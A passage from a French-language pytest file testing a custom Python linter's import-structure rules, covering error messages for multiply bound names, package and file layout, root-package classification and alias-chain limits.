    code, fichiers, _ = T28I_REFUS["r3_fichier_importe_deux_globales"]
    msgs = _t28i_messages(make_module, "t28i_msg_multi", code, fichiers, "A013 module.py")
    assert any("nom lie a plusieurs imports ou alias differents dans le fichier importe" in m
               for m in msgs), msgs
    code, fichiers, _ = T28I_REFUS["r3_c3_racine_nom_et_fichier"]
    msgs = _t28i_messages(make_module, "t28i_msg_racine", code, fichiers, "A013 b.py")
    assert any("module.py (paquet de la racine) lie 'aide'" in m for m in msgs), msgs


def test_t28i_r3_main_est_un_paquet_racine_du_moteur() -> None:
    from core.linter import ENGINE_ROOT_PACKAGES
    assert {"__main__", "__mp_main__"} <= ENGINE_ROOT_PACKAGES


def test_t28i_r2_disposition_nomme_le_fichier(make_module) -> None:
    code, fichiers, _ = T28I_REFUS["r2g_fichier_a_cote_du_paquet"]
    msgs = _t28i_messages(make_module, "t28i_msg_disposition", code, fichiers, "A013 aide.py")
    assert any("fichier 'aide.py' a cote du paquet 'aide/'" in m for m in msgs), msgs
    code, fichiers, _ = T28I_REFUS["r2g_fichier_pyw"]
    msgs = _t28i_messages(make_module, "t28i_msg_pyw", code, fichiers, "A013 aide.pyw")
    assert any("fichier .pyw interdit hors tests (aide.pyw)" in m for m in msgs), msgs


def test_t28i_r2_paquets_racine_du_moteur_classes() -> None:
    """Chaque dossier Python de la racine du moteur est un paquet du moteur
    (A014 s'il est importe par un module) ou un dossier hors production :
    un nouveau paquet du moteur doit etre ajoute a ENGINE_ROOT_PACKAGES."""
    from core.linter import ENGINE_PACKAGES, ENGINE_ROOT_PACKAGES, NON_PROD_PACKAGES
    racine = Path(__file__).resolve().parent.parent
    dossiers = {d.name for d in racine.iterdir()
                if d.is_dir() and not d.name.startswith((".", "_")) and next(d.rglob("*.py"), None)}
    assert dossiers <= ENGINE_PACKAGES | ENGINE_ROOT_PACKAGES | NON_PROD_PACKAGES, dossiers


def test_t28i_dossier_sans_init_nomme_le_dossier(make_module) -> None:
    code, fichiers, _ = T28I_REFUS["n8_espace_de_noms_par_attribut"]
    msgs = _t28i_messages(make_module, "t28i_msg_espace", code, fichiers, "A013 module.py")
    assert any("sans __init__.py" in m and "(outils)" in m and "__init__.py" in m
               for m in msgs), msgs


def test_t28i_budget_des_alias_refus_nomme(make_module) -> None:
    """Point fixe des alias au-dela de son budget (un meme nom relie a chaque
    maillon d'une chaine ecrite a l'envers) : refus, fail-closed, qui nomme
    l'alias dans le fichier lint (A020) et le fichier importe (A013)."""
    lignes = (["import json"] + [f"x{i} = x{i - 1}" for i in range(30, 0, -1)] + ["x0 = json"]
              + [f"h = x{i}.a" for i in range(1, 31)])
    fichiers = {"aide.py": "\n".join(lignes) + "\n"}
    code = _t28i("from .aide import h\n")
    assert any("suivi des alias inacheve" in m for m in _t28i_messages(
        make_module, "t28i_budget_a020", code, fichiers, "A020 aide.py"))
    assert any("chaines d'alias trop longues ou circulaires (aide.py)" in m for m in _t28i_messages(
        make_module, "t28i_budget_a013", code, fichiers, "A013 module.py"))
